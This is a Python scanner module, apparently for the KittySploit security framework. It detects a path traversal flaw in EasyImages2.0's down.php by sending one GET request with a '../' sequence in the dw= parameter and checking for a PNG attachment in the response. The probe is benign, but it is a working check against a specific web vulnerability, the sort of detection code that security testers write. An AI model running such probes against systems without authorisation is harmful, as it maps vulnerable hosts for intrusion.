#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""EasyImages2.0 <= 2.8.6 path traversal in app/down.php (CVE-2026-117566)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_PNG_MAGIC = b"\x89PNG\r\n\x1a\n"


class Module(Scanner, Http_client):
    __info__ = {
        "name": "EasyImages2.0 CVE-2026-117566 path traversal detect",
        "description": (
            "Detects CVE-2026-117566: down.php dw= parameter traversal "
            "downloads 1-001.png outside intended docs path."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": "CVE-2026-117566",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-117566"],
        "tags": ["web", "scanner", "easyimages", "lfi", "cve-2026-117566"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 1,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals"],
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            "/app/down.php?dw=docs/../docs/images/1-001.png",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            return False
        hdr = str(r.headers).lower()
        if "content-disposition:" not in hdr:
            return False
        if 'attachment;filename=1-001.png' not in hdr:
            return False
        raw = r.content or b""
        if not raw.startswith(_PNG_MAGIC):
            return False
        self.set_info(
            severity="high",
            cve="CVE-2026-117566",
            reason="EasyImages down.php path traversal served PNG attachment",
            confidence="high",
        )
        return True